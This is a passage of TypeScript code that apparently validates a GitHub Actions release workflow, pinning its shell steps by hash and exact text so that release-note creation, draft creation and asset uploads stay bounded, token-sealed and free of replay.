      (stepBody) => stepBody.startsWith("set -euo pipefail\n") && stepBody.includes(LOWERCASE_PROXY_UNSET)
    ) &&
    mutationMatchCount(splitTokenBodies.join("\n"), freshGithubConfig) === expectedFreshGithubConfigCount &&
    npmPublisherPinIsExact;
  if (splitJobs === null ? !legacySecretStepEnvIsSealed : !splitSecretStepEnvIsSealed) {
    problems.push(
      "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
    );
  }
  const expectedUploadHash = createHash("sha256")
    .update(releaseTransactionRuntimeSnapshot(upload), "utf8")
    .digest("hex");
  const reviewedCodeStep = namedStep(
    yamlSteps(splitJobs?.githubRelease ?? {}),
    "Assert reviewed privileged code identity"
  );
  const reviewedCodeRun = runBody(reviewedCodeStep);
  const splitUploadIsExact =
    splitJobs !== null &&
    uploadWrapper ===
      "set -euo pipefail\n/bin/bash --noprofile --norc -p -e -o pipefail .github/scripts/release-mcpb-github-transaction.sh" &&
    uploadStep?.["working-directory"] === `\${{ runner.temp }}/release-handoff` &&
    reviewedCodeStep?.["working-directory"] === `\${{ runner.temp }}/release-handoff` &&
    mutationMatchCount(
      reviewedCodeRun,
      `printf '%s  %s\\n' '${sha256(`${releaseTransactionRuntimeSnapshot(upload)}\n`)}' '.github/scripts/release-mcpb-github-transaction.sh'`
    ) === 1 &&
    mutationMatchCount(reviewedCodeRun, "} | sha256sum -c -") === 1;
  const legacyUploadIsExact =
    uploadWrapper === releaseTransactionWrapper(expectedUploadHash) &&
    yamlRecord(uploadStep?.env)?.MCPB_RELEASE_WORKFLOW_SHA === `\${{ github.workflow_sha }}`;
  if (splitJobs === null ? !legacyUploadIsExact : !splitUploadIsExact) {
    problems.push("GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot");
  }
  const releaseTestStep = namedStep(steps, "Test exact source without npm or contents-write tokens");
  const releaseTestEnv = yamlRecord(releaseTestStep?.env);
  if (
    steps.filter((step) => step.name === "Test exact source without npm or contents-write tokens").length !== 1 ||
    runBody(releaseTestStep) !== "npm test" ||
    releaseTestEnv !== null
  ) {
    problems.push("release-time tests must run without npm or contents-write tokens");
  }
  // These hashes deliberately freeze the complete status-envelope parser and
  // both write-authorizing call sites. Substring inventories cannot detect an
  // additive `|| true`, a forced return code, or a second fail-open branch.
  const preflightLatestHelper = boundedBlock(preflight, "github_latest_read() {", "\nVERSION=");
  const uploadLatestHelper = boundedBlock(upload, "github_latest_read() {", "\nVERSION=");
  const preflightLatestCaller = boundedBlock(preflight, "assert_stable_github_advance() {", "\nfor LOCAL_ASSET");
  const uploadLatestCaller = boundedBlock(
    upload,
    "# The stable-channel guard is deliberately after reserve",
    "\n    PATCH_EXIT=0"
  );
  if (
    mutationMatchCount(workflow, "github_latest_read() {") !== 2 ||
    mutationMatchCount(workflow, "GITHUB_LATEST_EXIT=$?") !== 2 ||
    mutationMatchCount(workflow, "GITHUB_LATEST_SNAPSHOT") !== 6 ||
    mutationMatchCount(
      workflow,
      '.documentation_url == "https://docs.github.com/rest/releases/releases#get-the-latest-release"'
    ) !== 2 ||
    (splitJobs === null && preflightLatestHelper !== uploadLatestHelper) ||
    sha256(preflightLatestHelper) !== "46b6a5d80735d489f616088c0bfb839adb89332e86a3edc23df20aa3dbbab817" ||
    sha256(preflightLatestCaller) !== "454974092ffab8215eadcf379d249cf79f7f6f70e0de22590c2f325e397a61e8" ||
    sha256(uploadLatestHelper) !== "3ff4d38b6abb734fd8cb602da3bee64942e4d086912946856943a2ec76601224" ||
    sha256(uploadLatestCaller) !== "cf1b541a23bccf326d04456e9497f82f0b06fe07367d0d16576dfb4059cf2418"
  ) {
    problems.push("GitHub latest-release absence must be one strict HTTP identity, never stderr text");
  }
  const releaseBodyStepIndex = steps.findIndex((step) => step.name === "Materialize bounded GitHub Release body");
  const deterministicRecordsIndex = steps.findIndex(
    (step) => step.name === "Prepare deterministic Basic release records"
  );
  const preflightStepIndex = steps.findIndex((step) => step.name === preflightStepName);
  const npmPublicationIndex = steps.findIndex(
    (step) =>
      step.name === "Publish exact npm tarball with Trusted Publishing or verify rerun" ||
      step.name === "Publish with provenance or verify an exact prior publication"
  );
  // The GitHub-only topology must not carry an npm publication step at all; every topology that still
  // publishes to npm must run it after the deterministic preflight.
  const npmPublicationOrderIsExact =
    splitJobs !== null && !splitPublishesToNpm ? npmPublicationIndex < 0 : npmPublicationIndex > preflightStepIndex;
  const releaseBodyEnvPins = {
    MCPB_RELEASE_BODY_PATH: `\${{ steps.release_body.outputs.path }}`,
    MCPB_RELEASE_BODY_SHA256: `\${{ steps.release_body.outputs.sha256 }}`,
    MCPB_RELEASE_BODY_BYTES: `\${{ steps.release_body.outputs.bytes }}`,
    MCPB_RELEASE_BODY_CHARS: `\${{ steps.release_body.outputs.chars }}`
  } as const;
  const releaseBodyEnvKeys = Object.keys(releaseBodyEnvPins);
  const releaseBodyConsumerSteps = [preflightStep, prepareStep, uploadStep];
  const releaseBodyEnvCarriers = steps.filter((step) => {
    const env = yamlRecord(step.env);
    return env !== null && releaseBodyEnvKeys.some((key) => Object.hasOwn(env, key));
  });
  const legacyReleaseBodyConsumerEnvIsExact =
    releaseBodyEnvCarriers.length === 3 &&
    releaseBodyConsumerSteps.every((step) => {
      const env = yamlRecord(step?.env);
      return (
        env !== null &&
        releaseBodyEnvKeys.every((key) => env[key] === releaseBodyEnvPins[key as keyof typeof releaseBodyEnvPins])
      );
    });
  const splitReleaseBodyConsumerEnvIsExact =
    releaseBodyEnvCarriers.length === 3 &&
    Object.entries(releaseBodyEnvPins).every(([key, value]) => yamlRecord(preflightStep?.env)?.[key] === value) &&
    [prepareStep, uploadStep].every((step) => {
      const env = yamlRecord(step?.env);
      return (
        env?.MCPB_RELEASE_BODY_PATH === `\${{ runner.temp }}/release-handoff/release-notes.md` &&
        env?.MCPB_RELEASE_BODY_SHA256 === `\${{ needs.verify.outputs.release_body_sha256 }}` &&
        env?.MCPB_RELEASE_BODY_BYTES === `\${{ needs.verify.outputs.release_body_bytes }}` &&
        env?.MCPB_RELEASE_BODY_CHARS === `\${{ needs.verify.outputs.release_body_chars }}`
      );
    });
  const releaseBodyConsumerEnvIsExact =
    splitJobs === null ? legacyReleaseBodyConsumerEnvIsExact : splitReleaseBodyConsumerEnvIsExact;
  const frozenAwkAnchor = '# Frozen release.m389 identity anchor only: awk -v heading="## [$VERSION] — "';
  const receiptKeys = '(keys | sort) == ["bytes", "chars", "path", "sha256"]';
  const receiptByteBound = '(.bytes | type == "number" and floor == . and . > 0 and . <= 125000)';
  const receiptCharacterBound = '(.chars | type == "number" and floor == . and . > 0 and . <= 125000)';
  const bodyProducerIsExact =
    steps.filter((step) => step.name === "Materialize bounded GitHub Release body").length === 1 &&
    releaseBodyStep?.id === "release_body" &&
    releaseBodyStep?.shell === protectedShell &&
    yamlRecord(releaseBodyStep?.env) === null &&
    deterministicRecordsIndex >= 0 &&
    releaseBodyStepIndex > deterministicRecordsIndex &&
    preflightStepIndex > releaseBodyStepIndex &&
    npmPublicationOrderIsExact &&
    releaseBodyRun.startsWith("set -euo pipefail\nbuiltin umask 077\n") &&
    mutationMatchCount(releaseBodyRun, "release-body-create") === 1 &&
    releaseBodyRun.includes('release-body-create "$VERSION" "$RELEASE_BODY_PATH" < CHANGELOG.md') &&
    releaseBodyRun.includes('RELEASE_BODY_DIR=$(/usr/bin/mktemp -d "$RUNNER_TEMP/enquire-release-body.XXXXXX")') &&
    releaseBodyRun.includes('RELEASE_BODY_PATH="$RELEASE_BODY_DIR/release-notes.md"') &&
    releaseBodyRun.includes("/usr/bin/jq --compact-output --slurp --exit-status") &&
    releaseBodyRun.includes("if length == 1 then .[0] else empty end |") &&
    mutationMatchCount(releaseBodyRun, receiptKeys) === 1 &&
    mutationMatchCount(releaseBodyRun, receiptByteBound) === 1 &&
    mutationMatchCount(releaseBodyRun, receiptCharacterBound) === 1 &&
    releaseBodyRun.includes('[ "$RECEIPT_PATH" != "$RELEASE_BODY_PATH" ]') &&
    mutationMatchCount(releaseBodyRun, "printf 'path=%s\\n'") === 1 &&
    mutationMatchCount(releaseBodyRun, "printf 'sha256=%s\\n'") === 1 &&
    mutationMatchCount(releaseBodyRun, "printf 'bytes=%s\\n'") === 1 &&
    mutationMatchCount(releaseBodyRun, "printf 'chars=%s\\n'") === 1 &&
    mutationMatchCount(releaseBodyRun, '>> "$GITHUB_OUTPUT"') === 1 &&
    !releaseBodyRun.includes("GITHUB_ENV") &&
    !releaseBodyRun.includes("body=");
  const releaseBodyAuditInvocation = 'release-body-audit "$NOTES"';
  const releaseBodyAuditBeforeCreate =
    '"$MCPB_RELEASE_BODY_SHA256" "$MCPB_RELEASE_BODY_BYTES" "$MCPB_RELEASE_BODY_CHARS" >/dev/null\n' +
    "CREATE_EXIT=0\n" +
    "set +e\n" +
    `"$TIMEOUT_BIN" --kill-after=10s 300s "$GH_BIN" "\${CREATE_ARGS[@]}"`;
  if (
    !bodyProducerIsExact ||
    !releaseBodyConsumerEnvIsExact ||
    mutationMatchCount(workflow, frozenAwkAnchor) !== 3 ||
    mutationMatchCount(workflow, 'awk -v heading="## [$VERSION] — "') !== 3 ||
    mutationMatchCount(workflow, "NOTES=$(awk") !== 0 ||
    mutationMatchCount(workflow, 'NOTES="$MCPB_RELEASE_BODY_PATH"') !== 3 ||
    mutationMatchCount(workflow, 'EXPECTED_RELEASE_NAME="$TAG" EXPECTED_RELEASE_BODY="$NOTES"') !== 3 ||
    mutationMatchCount(workflow, 'EXPECTED_RELEASE_BODY_SHA256="$MCPB_RELEASE_BODY_SHA256"') !== 3 ||
    mutationMatchCount(workflow, 'EXPECTED_RELEASE_BODY_BYTES="$MCPB_RELEASE_BODY_BYTES"') !== 3 ||
    mutationMatchCount(workflow, 'EXPECTED_RELEASE_BODY_CHARS="$MCPB_RELEASE_BODY_CHARS"') !== 3 ||
    workflow.includes("EXPECTED_RELEASE_BODY_FILE") ||
    workflow.includes("See [CHANGELOG.md]") ||
    workflow.includes("NOTES_BODY") ||
    (workflow.match(/^[ \t]*NOTES=\$\(/gmu) ?? []).length !== 0 ||
    mutationMatchCount(workflow, "release-body-create") !== 1 ||
    mutationMatchCount(workflow, "release-body-audit") !== 1 ||
    mutationMatchCount(prepare, releaseBodyAuditInvocation) !== 1 ||
    !prepare.includes(releaseBodyAuditBeforeCreate) ||
    (workflow.match(/--notes(?:[ =]|$)/gmu) ?? []).length !== 0 ||
    mutationMatchCount(workflow, '--notes-file "$NOTES"') !== 1
  ) {
    problems.push("every release snapshot must bind the exact canonical title and CHANGELOG body");
  }
  const createReserve = 'require_job_reserve 3600 "GitHub draft creation"';
  const createArgs = `CREATE_ARGS=(release create "$TAG" --repo "\${{ github.repository }}" \\\n  --title "$TAG" --notes-file "$NOTES" --draft --verify-tag)`;
  const createChannelBlock =
    splitJobs === null
      ? `if [ "\${{ steps.dist_tag.outputs.tag }}" != "latest" ]; then\n` + "  CREATE_ARGS+=(--prerelease)\n" + "fi"
      : 'if [ "$MCPB_RELEASE_CHANNEL" != "latest" ]; then\n  CREATE_ARGS+=(--prerelease)\nfi';
  const createCommand = `"$TIMEOUT_BIN" --kill-after=10s 300s "$GH_BIN" "\${CREATE_ARGS[@]}"`;
  const createRecovery = "for (( create_recovery_attempt=1; create_recovery_attempt<=12;";
  const createReserveIndex = prepare.indexOf(createReserve);
  const createTagIndex = prepare.indexOf("assert_remote_tag_identity", createReserveIndex);
  const createAuditIndex = prepare.indexOf(releaseBodyAuditInvocation, createTagIndex);
  const createCommandIndex = prepare.indexOf(createCommand, createAuditIndex);
  const createRecoveryIndex = prepare.indexOf(createRecovery, createCommandIndex);
  const createActionIndex = prepare.indexOf('RECOVERY_ACTION" != "reuse_published"', createRecoveryIndex);
  const createActionErrorIndex = prepare.indexOf(
    "Draft create readback produced unsafe release action",
    createActionIndex
  );
  const createPostTagIndex = prepare.indexOf("assert_remote_tag_identity", createActionErrorIndex);
  const createConfirmationIndex = prepare.indexOf("Confirmed exact release $TAG", createPostTagIndex);
  if (
    mutationMatchCount(prepare, createArgs) !== 1 ||
    assignmentLineCount(prepare, "TAG") !== 1 ||
    mutationMatchCount(prepare, "CREATE_ARGS=(") !== 1 ||
    mutationMatchCount(prepare, createChannelBlock) !== 1 ||
    mutationMatchCount(prepare, "CREATE_ARGS+=(") !== 1 ||
    mutationMatchCount(prepare, createCommand) !== 1 ||
    mutationMatchCount(prepare, 'release create "$TAG"') !== 1 ||
    mutationMatchCount(prepare, releaseBodyAuditInvocation) !== 1 ||
    !prepare.includes('NOTES="$MCPB_RELEASE_BODY_PATH"') ||
    prepare.includes("NOTES=$(awk") ||
    prepare.includes("See [CHANGELOG.md]") ||
    !prepare.includes(NPM_RESERVE_DEADLINE_GUARD) ||
    !prepare.includes("CREATE_EXIT=$?") ||
    !prepare.includes("authoritative reads must prove one exact safe release state") ||
    !prepare.includes("flatten-pages release") ||
    !prepare.includes("flatten-pages asset") ||
    !prepare.includes('RECOVERY_ACTION" != "resume_draft"') ||
    !prepare.includes('RECOVERY_ACTION" != "publish_draft"') ||
    !prepare.includes('RECOVERY_ACTION" != "reuse_published"') ||
    createReserveIndex < 0 ||
    createTagIndex <= createReserveIndex ||
    createAuditIndex <= createTagIndex ||
    createCommandIndex <= createAuditIndex ||
    createRecoveryIndex <= createCommandIndex ||
    createActionIndex <= createRecoveryIndex ||
    createActionErrorIndex <= createActionIndex ||
    createPostTagIndex <= createActionErrorIndex ||
    createConfirmationIndex <= createPostTagIndex
  ) {
    problems.push("draft creation must be one bounded write followed by exact readback without replay");
  }

  const uploadPost = "--fail-with-body --silent --show-error --request POST --retry 0";
  const uploadTarget = '"$UPLOAD_BASE?name=$ENCODED_NAME")';
  const releaseStatePayload = "'{release: $release, assets: $assets}')";
  const metadataProjection = "[.[] | {name, content_type, size, digest}] | sort_by(.name)";
  const exactUploadCurl =
    'UPLOAD_STATUS=$("$TIMEOUT_BIN" --kill-after=10s 310s "$CURL_BIN" --disable \\\n' +
    "  --fail-with-body --silent --show-error --request POST --retry 0 \\\n" +
    "  --proxy '' --proto '=https' --tlsv1.2 --max-redirs 0 \\\n" +
    "  --connect-timeout 10 --max-time 300 --max-filesize 1048576 \\\n" +
    '  -H "Authorization: Bearer $GH_TOKEN" \\\n' +
    '  -H "Accept: application/vnd.github+json" \\\n' +
    '  -H "X-GitHub-Api-Version: 2022-11-28" \\\n' +
    '  -H "Content-Type: application/octet-stream" \\\n' +
    '  --data-binary "@$LOCAL_ASSET" --output "$UPLOAD_RESPONSE" --write-out \'%{http_code}\' \\\n' +
    '  "$UPLOAD_BASE?name=$ENCODED_NAME")';
  const uploadCurlBody = normalizedIndentedBlock(upload, 'UPLOAD_STATUS=$("$TIMEOUT_BIN"', "UPLOAD_EXIT=$?");
  const uploadDraftGuard = 'if [ "$PREWRITE_ACTION" != "resume_draft" ] || [ "$PREWRITE_NAME_COUNT" -ne 0 ]; then';
  const uploadConfirmGuard = 'if [ "$CONFIRM_ACTION" != "resume_draft" ] || [ "$CONFIRM_NAME_COUNT" -ne 0 ] ||';
  const uploadConfirmProjectionGuard = '[ "$CONFIRM_ASSET_PROJECTION" != "$CONFIRM_LOCAL_SUBSET" ]; then';
  const prewriteStateSource = `PREWRITE_STATE=$(jq -n --argjson release "$CURRENT_RELEASE" --argjson assets "$CURRENT_ASSETS"`;
  const prewriteActionSource = `PREWRITE_ACTION=$(printf '%s' "$PREWRITE_STATE" | release_state | jq -r '.action')`;
  const prewriteNameCountSource = `PREWRITE_NAME_COUNT=$(printf '%s' "$CURRENT_ASSETS" | jq --arg name "$NAME"`;
  const prewriteProjectionSource = `PREWRITE_ASSET_PROJECTION=$(printf '%s' "$CURRENT_ASSETS" | jq -cS`;
  const prewriteLocalSubsetSource = `PREWRITE_LOCAL_SUBSET=$(jq -cn --argjson local "$LOCAL_ASSET_PROJECTION"`;
  const prewriteLocalSubsetRemoteSource = '--argjson remote "$CURRENT_ASSETS"';
  const prewriteProjectionGuard = '[ "$PREWRITE_ASSET_PROJECTION" != "$PREWRITE_LOCAL_SUBSET" ]; then';
  const confirmStateSource = `CONFIRM_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE" --argjson assets "$CONFIRM_ASSETS"`;
  const confirmActionSource = `CONFIRM_ACTION=$(printf '%s' "$CONFIRM_STATE" | release_state | jq -r '.action')`;
  const confirmNameCountSource = `CONFIRM_NAME_COUNT=$(printf '%s' "$CONFIRM_ASSETS" | jq --arg name "$NAME"`;
  const confirmProjectionSource = `CONFIRM_ASSET_PROJECTION=$(printf '%s' "$CONFIRM_ASSETS" | jq -cS`;
  const confirmLocalSubsetSource = `CONFIRM_LOCAL_SUBSET=$(jq -cn --argjson local "$LOCAL_ASSET_PROJECTION"`;
  const confirmLocalSubsetRemoteSource = '--argjson remote "$CONFIRM_ASSETS"';
  const localSubsetProjection =
    "[$local[] | . as $candidate | select(any($remote[]; .name == $candidate.name))] | sort_by(.name)";
  const uploadConfirmCall = 'if ! confirm_exact_draft_identity "Immediate pre-upload confirmation for $NAME"; then';
  const uploadBaseSource = `UPLOAD_BASE=\${CONFIRM_UPLOAD_URL%%\\{*}`;
  const prewriteAuthorizationBlock = normalizedIndentedBlock(upload, prewriteStateSource, uploadConfirmCall);
  const confirmAuthorizationBlock = normalizedIndentedBlock(upload, uploadConfirmCall, uploadBaseSource);
  const hasExactPrewriteAuthorizationBlock =
    sha256(prewriteAuthorizationBlock) === "1c6761bb54fe84f3adb666b82c80b39261bc023b92dde7c6d1cde631a649d852";
  const hasExactConfirmAuthorizationBlock =
    sha256(confirmAuthorizationBlock) === "fa471513b99a728dea4dfdfa7354a7c9a26d71808e417c68c4de455f567f105b";
  const absenceLoop = "for (( absence_attempt=1; absence_attempt<=12;";
  const uploadReserve = 'require_job_reserve 1500 "release asset upload for $NAME"';
  const uploadRecovery = "for (( upload_recovery_attempt=1; upload_recovery_attempt<=12;";
  const absenceIndex = upload.indexOf(absenceLoop);
  const uploadReserveIndex = upload.indexOf(uploadReserve, absenceIndex);
  const uploadTagIndex = upload.indexOf("assert_remote_tag_identity", uploadReserveIndex);
  const uploadRefreshIndex = upload.indexOf("Immediate pre-upload reconciliation for $NAME", uploadTagIndex);
  const prewriteStateSourceIndex = upload.indexOf(prewriteStateSource, uploadRefreshIndex);
  const prewriteActionSourceIndex = upload.indexOf(prewriteActionSource, prewriteStateSourceIndex);
  const prewriteNameCountSourceIndex = upload.indexOf(prewriteNameCountSource, prewriteActionSourceIndex);
  const uploadDraftGuardIndex = upload.indexOf(uploadDraftGuard, prewriteNameCountSourceIndex);
  const prewriteProjectionSourceIndex = upload.indexOf(prewriteProjectionSource, uploadDraftGuardIndex);
  const prewriteLocalSubsetSourceIndex = upload.indexOf(prewriteLocalSubsetSource, prewriteProjectionSourceIndex);
  const prewriteLocalSubsetRemoteSourceIndex = upload.indexOf(
    prewriteLocalSubsetRemoteSource,
    prewriteLocalSubsetSourceIndex
  );
  const prewriteProjectionGuardIndex = upload.indexOf(prewriteProjectionGuard, prewriteLocalSubsetRemoteSourceIndex);
  const uploadConfirmIndex = upload.indexOf(
    "Immediate pre-upload confirmation for $NAME",
    prewriteProjectionGuardIndex
  );
  const uploadConfirmStateIndex = upload.indexOf(confirmStateSource, uploadConfirmIndex);
  const uploadConfirmActionSourceIndex = upload.indexOf(confirmActionSource, uploadConfirmStateIndex);
  const uploadConfirmNameCountSourceIndex = upload.indexOf(confirmNameCountSource, uploadConfirmActionSourceIndex);
  const uploadConfirmProjectionSourceIndex = upload.indexOf(confirmProjectionSource, uploadConfirmNameCountSourceIndex);
  const uploadConfirmLocalSubsetSourceIndex = upload.indexOf(
    confirmLocalSubsetSource,
    uploadConfirmProjectionSourceIndex
  );
  const uploadConfirmLocalSubsetRemoteSourceIndex = upload.indexOf(
    confirmLocalSubsetRemoteSource,
    uploadConfirmLocalSubsetSourceIndex
  );
  const uploadConfirmGuardIndex = upload.indexOf(uploadConfirmGuard, uploadConfirmLocalSubsetRemoteSourceIndex);
  const uploadConfirmProjectionGuardIndex = upload.indexOf(uploadConfirmProjectionGuard, uploadConfirmGuardIndex);
  const uploadConfirmErrorIndex = upload.indexOf("Final pre-upload snapshot is not", uploadConfirmProjectionGuardIndex);
  const uploadUrlGuardIndex = upload.indexOf(
    "GitHub release upload URL is not bound to the exact repository and release ID",
    uploadConfirmErrorIndex
  );
  const uploadRehashIndex = upload.indexOf("Canonical local release asset changed before upload", uploadUrlGuardIndex);
  const uploadBaseIndex = upload.indexOf(uploadBaseSource, uploadRehashIndex);
  const uploadPostIndex = upload.indexOf(uploadPost, uploadBaseIndex);
  const uploadTargetIndex = upload.indexOf(uploadTarget, uploadPostIndex);
  const uploadRecoveryIndex = upload.indexOf(uploadRecovery, uploadPostIndex);
  const uploadRecoveryEndIndex = upload.indexOf(
    "Ambiguous upload never exposed exact asset $NAME",
    uploadRecoveryIndex
  );
  const uploadPostTagIndex = upload.indexOf("assert_remote_tag_identity", uploadRecoveryEndIndex);
  const uploadIdentityIndex = upload.indexOf('if [ "$MATCH_COUNT" -ne 1 ]; then', uploadPostTagIndex);
  if (
    mutationMatchCount(upload, "--request POST") !== 1 ||
    mutationMatchCount(upload, uploadPost) !== 1 ||
    mutationMatchCount(upload, uploadTarget) !== 1 ||
    uploadCurlBody !== exactUploadCurl ||
    mutationMatchCount(upload, uploadDraftGuard) !== 1 ||
    mutationMatchCount(upload, uploadConfirmGuard) !== 1 ||
    mutationMatchCount(upload, uploadConfirmProjectionGuard) !== 1 ||
    mutationMatchCount(upload, prewriteStateSource) !== 1 ||
    mutationMatchCount(upload, prewriteActionSource) !== 1 ||
    mutationMatchCount(upload, prewriteNameCountSource) !== 1 ||
    mutationMatchCount(upload, prewriteProjectionSource) !== 1 ||
    mutationMatchCount(upload, prewriteLocalSubsetSource) !== 1 ||
    mutationMatchCount(upload, prewriteLocalSubsetRemoteSource) !== 1 ||
    mutationMatchCount(upload, prewriteProjectionGuard) !== 1 ||
    mutationMatchCount(upload, confirmStateSource) !== 1 ||
    mutationMatchCount(upload, confirmActionSource) !== 1 ||
    mutationMatchCount(upload, confirmNameCountSource) !== 1 ||
    mutationMatchCount(upload, confirmProjectionSource) !== 1 ||
    mutationMatchCount(upload, confirmLocalSubsetSource) !== 1 ||
    mutationMatchCount(upload, confirmLocalSubsetRemoteSource) !== 1 ||
    mutationMatchCount(upload, localSubsetProjection) !== 2 ||
    !hasExactPrewriteAuthorizationBlock ||
    !hasExactConfirmAuthorizationBlock ||
    mutationMatchCount(upload, '"$CURL_BIN"') !== 1 ||
    assignmentLineCount(upload, "TAG") !== 1 ||
    assignmentLineCount(upload, "RELEASE_ID") !== 1 ||
    assignmentLineCount(upload, "ENCODED_NAME") !== 1 ||
    assignmentLineCount(upload, "LOCAL_ASSET") !== 0 ||
    assignmentLineCount(upload, "LOCAL_SIZE") !== 2 ||
    assignmentLineCount(upload, "LOCAL_DIGEST") !== 2 ||
    assignmentLineCount(upload, "UPLOAD_EXIT") !== 2 ||
    assignmentLineCount(upload, "UPLOAD_STATUS") !== 1 ||
    assignmentLineCount(upload, "PREWRITE_STATE") !== 1 ||
    assignmentLineCount(upload, "PREWRITE_ACTION") !== 1 ||
    assignmentLineCount(upload, "PREWRITE_NAME_COUNT") !== 1 ||
    assignmentLineCount(upload, "PREWRITE_ASSET_PROJECTION") !== 1 ||
    assignmentLineCount(upload, "PREWRITE_LOCAL_SUBSET") !== 1 ||
    assignmentLineCount(upload, "CONFIRM_STATE") !== 1 ||
    assignmentLineCount(upload, "CONFIRM_ACTION") !== 1 ||
    assignmentLineCount(upload, "CONFIRM_NAME_COUNT") !== 1 ||
    assignmentLineCount(upload, "CONFIRM_ASSET_PROJECTION") !== 1 ||
    assignmentLineCount(upload, "CONFIRM_LOCAL_SUBSET") !== 1 ||
    mutationMatchCount(upload, "CONFIRM_UPLOAD_URL=") !== 1 ||
    mutationMatchCount(upload, "UPLOAD_BASE=") !== 1 ||
    !upload.includes(NPM_RESERVE_DEADLINE_GUARD) ||
    !upload.includes('"$CURL_BIN" --disable') ||
    !upload.includes("--proxy ''") ||
    !upload.includes("--proto '=https' --tlsv1.2 --max-redirs 0") ||
    !upload.includes("--connect-timeout 10 --max-time 300 --max-filesize 1048576") ||
    !upload.includes("ASSET_ABSENCE_OBSERVATIONS=$((ASSET_ABSENCE_OBSERVATIONS + 1))") ||
    !upload.includes('[ "$ASSET_ABSENCE_OBSERVATIONS" -ne 6 ]') ||
    !upload.includes("Canonical local release asset changed before upload") ||
    !upload.includes('CONFIRM_DRAFT" != "true"') ||
    mutationMatchCount(upload, "confirm_exact_draft_identity()") !== 1 ||
    mutationMatchCount(upload, "confirm_exact_draft_identity ") !== 2 ||
    mutationMatchCount(upload, "UPLOAD_EXIT=$?") !== 1 ||
    !upload.includes('UPLOAD_STATUS" = "201"') ||
    !upload.includes("Upload response was malformed") ||
    !upload.includes("without repeating POST") ||
    !upload.includes("Ambiguous upload never exposed exact asset") ||
    !upload.includes("manual recovery required") ||
    absenceIndex < 0 ||
    uploadReserveIndex <= absenceIndex ||
    uploadTagIndex <= uploadReserveIndex ||
    uploadRefreshIndex <= uploadTagIndex ||
    prewriteStateSourceIndex <= uploadRefreshIndex ||
    prewriteActionSourceIndex <= prewriteStateSourceIndex ||
    prewriteNameCountSourceIndex <= prewriteActionSourceIndex ||
    uploadDraftGuardIndex <= prewriteNameCountSourceIndex ||
    prewriteProjectionSourceIndex <= uploadDraftGuardIndex ||
    prewriteLocalSubsetSourceIndex <= prewriteProjectionSourceIndex ||
    prewriteLocalSubsetRemoteSourceIndex <= prewriteLocalSubsetSourceIndex ||
    prewriteProjectionGuardIndex <= prewriteLocalSubsetRemoteSourceIndex ||
    uploadConfirmIndex <= prewriteProjectionGuardIndex ||
    uploadConfirmStateIndex <= uploadConfirmIndex ||
    uploadConfirmActionSourceIndex <= uploadConfirmStateIndex ||
    uploadConfirmNameCountSourceIndex <= uploadConfirmActionSourceIndex ||
    uploadConfirmProjectionSourceIndex <= uploadConfirmNameCountSourceIndex ||
    uploadConfirmLocalSubsetSourceIndex <= uploadConfirmProjectionSourceIndex ||
    uploadConfirmLocalSubsetRemoteSourceIndex <= uploadConfirmLocalSubsetSourceIndex ||
    uploadConfirmGuardIndex <= uploadConfirmLocalSubsetRemoteSourceIndex ||
    uploadConfirmProjectionGuardIndex <= uploadConfirmGuardIndex ||
    upload.slice(uploadConfirmGuardIndex + uploadConfirmGuard.length, uploadConfirmProjectionGuardIndex).trim() !==
      "\\" ||
    uploadConfirmErrorIndex <= uploadConfirmProjectionGuardIndex ||
    uploadUrlGuardIndex <= uploadConfirmErrorIndex ||
    uploadRehashIndex <= uploadUrlGuardIndex ||
    uploadBaseIndex <= uploadRehashIndex ||
    uploadPostIndex <= uploadBaseIndex ||
    uploadTargetIndex <= uploadPostIndex ||
    uploadRecoveryIndex <= uploadPostIndex ||
    uploadRecoveryEndIndex <= uploadRecoveryIndex ||
    uploadPostTagIndex <= uploadRecoveryEndIndex ||
    uploadIdentityIndex <= uploadPostTagIndex
  ) {
    problems.push("each missing release asset must use one retry-free POST and exact no-replay reconciliation");
  }

  const projection = "[.[] | {id, name, state, content_type, size, digest}] | sort_by(.name)";
  const publishReserve = 'require_job_reserve 2400 "GitHub Release publication"';
  const finalAssetIdentitySource = `FINAL_ASSET_IDENTITY=$(printf '%s' "$FINAL_ASSETS" | jq -cS`;
  const publishReleaseSource = "PUBLISH_RELEASE=$CURRENT_RELEASE";
  const publishAssetsSource = "PUBLISH_ASSETS=$CURRENT_ASSETS";
  const publishStateSource = `PUBLISH_STATE=$(jq -n --argjson release "$PUBLISH_RELEASE" --argjson assets "$PUBLISH_ASSETS"`;
  const publishActionSource = `FINAL_ACTION=$(printf '%s' "$PUBLISH_STATE" | release_state | jq -r '.action')`;
  const publishAssetIdentitySource = `PUBLISH_ASSET_IDENTITY=$(printf '%s' "$PUBLISH_ASSETS" | jq -cS`;
  const immediatePublishStateReleaseSource = `IMMEDIATE_PUBLISH_STATE=$(jq -n --argjson release "$CURRENT_RELEASE"`;
  const immediatePublishStateAssetsSource = `--argjson assets "$CURRENT_ASSETS" '{release: $release, assets: $assets}')`;
  const immediatePublishActionSource = `FINAL_ACTION=$(printf '%s' "$IMMEDIATE_PUBLISH_STATE" | release_state | jq -r '.action')`;
  const immediateAssetIdentitySource = `IMMEDIATE_ASSET_IDENTITY=$(printf '%s' "$CURRENT_ASSETS" | jq -cS`;
  const confirmPublishStateReleaseSource = `CONFIRM_PUBLISH_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE"`;
  const confirmPublishStateAssetsSource = `--argjson assets "$CONFIRM_ASSETS" '{release: $release, assets: $assets}')`;
  const confirmPublishActionSource = `CONFIRM_PUBLISH_ACTION=$(printf '%s' "$CONFIRM_PUBLISH_STATE" | release_state | jq -r '.action')`;
  const confirmAssetIdentitySource = `CONFIRM_ASSET_IDENTITY=$(printf '%s' "$CONFIRM_ASSETS" | jq -cS`;
  const publishAssetIdentityGuard = '[ "$PUBLISH_ASSET_IDENTITY" != "$FINAL_ASSET_IDENTITY" ]';
  const immediateAssetIdentityGuard = '[ "$IMMEDIATE_ASSET_IDENTITY" != "$FINAL_ASSET_IDENTITY" ]';
  const publishConfirmActionGuard = 'if [ "$CONFIRM_PUBLISH_ACTION" != "publish_draft" ] ||';
  const publishConfirmIdentityGuard = '[ "$CONFIRM_ASSET_IDENTITY" != "$FINAL_ASSET_IDENTITY" ]; then';
  const publishDraftGate = 'if [ "$FINAL_ACTION" = "publish_draft" ]; then';
  const finalLocalProjectionSource = `FINAL_LOCAL_PROJECTION=$(printf '%s' "$FINAL_ASSETS" | jq -cS`;
